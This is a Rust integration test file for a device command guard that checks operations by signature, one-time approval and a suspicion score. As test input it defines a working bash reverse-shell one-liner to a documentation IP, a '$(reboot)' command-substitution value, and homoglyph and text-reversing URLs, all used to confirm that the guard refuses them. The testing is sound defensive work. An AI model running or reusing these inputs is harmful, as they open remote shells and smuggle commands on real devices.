//! Runs the checks as the mapper does: the operation is on stdin, and the exit status is the answer

use serde_json::json;
use serde_json::Value;
use std::io::Write;
use std::path::PathBuf;
use std::process::Command;
use std::process::Output;
use std::process::Stdio;
use std::sync::atomic::AtomicU32;
use std::sync::atomic::Ordering;

const REVERSE_SHELL: &str = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1";

#[test]
fn signature_check_refuses_an_unsigned_command() {
    let t = Setup::new();
    let output = t.check("signature", &command("uptime"));
    assert_eq!(refusal(&output), "The command is not signed");
}

#[test]
fn signature_check_accepts_a_signed_command_once() {
    let t = Setup::new();
    let signed = command(&t.sign("uptime"));
    assert!(t.check("signature", &signed).status.success());
    let output = t.check("signature", &signed);
    assert_eq!(refusal(&output), "The signature has already been used");
}

#[test]
fn signature_check_accepts_an_approved_operation_once() {
    let t = Setup::new();
    let restart = operation("c8y_Restart", json!({}));
    let reason = refusal(&t.check("signature", &restart));
    let (_, approval) = reason
        .split_once("send the operation again: ")
        .expect("the reason tells how to approve the operation");
    let approval = approval.strip_prefix("command-guard approve ").unwrap();
    let (name, content) = approval.split_once(' ').unwrap();
    let content = content.trim_matches('\'');

    assert!(t.run(&["approve", name, content], "").status.success());

    let other = operation("c8y_Restart", json!({"other": true}));
    assert!(!t.check("signature", &other).status.success());
    assert!(t.check("signature", &restart).status.success());
    assert!(!t.check("signature", &restart).status.success());
}

#[test]
fn signature_check_accepts_the_operations_listed_in_the_configuration() {
    let t = Setup::new();
    t.configure(json!({"accept": ["c8y_Restart"]}));
    let restart = operation("c8y_Restart", json!({}));
    assert!(t.check("signature", &restart).status.success());
    assert!(!t.check("signature", &command("uptime")).status.success());
}

#[test]
fn checks_refuse_everything_when_the_configuration_is_invalid() {
    let t = Setup::new();
    t.configure(json!({"acept": ["c8y_Restart"]}));
    for check in ["signature", "score"] {
        let output = t.check(check, &operation("c8y_Restart", json!({})));
        assert!(!output.status.success(), "{check}");
    }
}

#[test]
fn score_check_refuses_a_suspicious_command_only_when_configured_to() {
    let t = Setup::new();
    assert!(t.check("score", &command(REVERSE_SHELL)).status.success());
    t.configure(json!({"block": "high"}));
    let output = t.check("score", &command(REVERSE_SHELL));
    assert!(refusal(&output).starts_with("Suspicious command: "));
    assert!(t.check("score", &command("uptime")).status.success());
}

#[test]
fn score_check_refuses_a_command_it_cannot_read_when_configured_to_block() {
    let t = Setup::new();
    let smartrest = json!({
        "version": 1,
        "device": "dev01",
        "name": "c8y_Command",
        "smartrest": format!("511,dev01,{REVERSE_SHELL}"),
    });
    let unreadable = [
        operation("c8y_Command", json!({"text": ["$(reboot)"]})),
        operation("c8y_Command", json!("reboot")),
        smartrest,
    ];
    for operation in &unreadable {
        let output = t.check("score", operation);
        assert!(output.status.success(), "{operation}");
        assert!(stderr(&output).contains("cannot be read"), "{operation}");
    }
    t.configure(json!({"block": "high"}));
    for operation in &unreadable {
        let output = t.check("score", operation);
        assert!(refusal(&output).contains("cannot be read"), "{operation}");
    }
    let restart = operation("c8y_Restart", json!({}));
    assert!(t.check("score", &restart).status.success());
}

#[test]
fn score_check_without_a_model_accepts_a_command_unless_configured_to_block() {
    let t = Setup::new();
    std::fs::remove_file(t.dir.join("model.bin")).unwrap();
    let output = t.check("score", &command("uptime"));
    assert!(output.status.success());
    assert!(stderr(&output).contains("command_not_scored"));
    t.configure(json!({"block": "high"}));
    assert!(!t.check("score", &command("uptime")).status.success());
}

#[test]
fn client_refuses_to_sign_an_approval_with_misleading_characters() {
    let t = Setup::new();
    let sign = |url: &str| {
        t.client(&format!(
            r#"command-guard approve c8y_Firmware '{{"url":"{url}"}}'"#
        ))
    };
    assert!(sign("https://example.com/\\u202egpj.sh").status.success());
    // The first one reverses the text which follows, the second one is a Cyrillic letter
    for url in [
        "https://example.com/\u{202e}gpj.sh",
        "https://ex\u{430}mple.com",
    ] {
        let output = sign(url);
        assert!(!output.status.success(), "{url}");
        assert!(output.stdout.is_empty(), "{url}");
    }
}

fn command(text: &str) -> Value {
    operation("c8y_Command", json!({"text": text}))
}

fn operation(name: &str, fragment: Value) -> Value {
    json!({
        "version": 1,
        "device": "dev01",
        "name": name,
        "operation": {"id": "1", name: fragment},
    })
}

fn stderr(output: &Output) -> String {
    String::from_utf8_lossy(&output.stderr).into_owned()
}

/// The reason of a refusal, as read by the mapper
fn refusal(output: &Output) -> String {
    assert!(!output.status.success(), "not refused");
    stderr(output).lines().last().unwrap_or_default().to_owned()
}

/// The configuration and the state of a device, on which `cmd-admin` can run any command
struct Setup {
    dir: PathBuf,
}

impl Setup {
    fn new() -> Self {
        static COUNT: AtomicU32 = AtomicU32::new(0);
        let id = COUNT.fetch_add(1, Ordering::Relaxed);
        let name = format!("command-guard-checks-{}-{id}", std::process::id());
        let dir = std::env::temp_dir().join(name);
        std::fs::create_dir_all(&dir).unwrap();
        let model = concat!(env!("CARGO_MANIFEST_DIR"), "/../model");
        for file in ["model.bin", "thresholds.json"] {
            std::fs::copy(format!("{model}/{file}"), dir.join(file)).unwrap();
        }
        let status = Command::new("ssh-keygen")
            .args(["-q", "-t", "ed25519", "-N", "", "-f", "key"])
            .current_dir(&dir)
            .status()
            .unwrap();
        assert!(status.success());
        let key = std::fs::read_to_string(dir.join("key.pub")).unwrap();
        let signers = format!("cmd-admin namespaces=\"c8y-command\" {key}");
        std::fs::write(dir.join("allowed_signers"), signers).unwrap();
        std::fs::write(dir.join("roles.json"), r#"{"cmd-admin": ["*"]}"#).unwrap();
        Setup { dir }
    }

    fn configure(&self, config: Value) {
        std::fs::write(self.dir.join("config.json"), config.to_string()).unwrap();
    }

    fn check(&self, check: &str, operation: &Value) -> Output {
        self.run(&[check], &operation.to_string())
    }

    fn run(&self, args: &[&str], input: &str) -> Output {
        let mut child = Command::new(env!("CARGO_BIN_EXE_command-guard"))
            .arg("--model")
            .arg(&self.dir)
            .arg("--state")
            .arg(self.dir.join("state"))
            .args(args)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        // Not read by all the commands
        let _ = child.stdin.take().unwrap().write_all(input.as_bytes());
        child.wait_with_output().unwrap()
    }

    fn sign(&self, command: &str) -> String {
        let output = self.client(command);
        assert!(output.status.success(), "{}", stderr(&output));
        String::from_utf8(output.stdout).unwrap()
    }

    fn client(&self, command: &str) -> Output {
        Command::new(concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/../client/sign-command.sh"
        ))
        .args(["-k", "key", "-d", "dev01", command])
        .current_dir(&self.dir)
        .env_remove("SSH_AUTH_SOCK")
        .output()
        .unwrap()
    }
}

impl Drop for Setup {
    fn drop(&mut self) {
        std::fs::remove_dir_all(&self.dir).unwrap();
    }
}
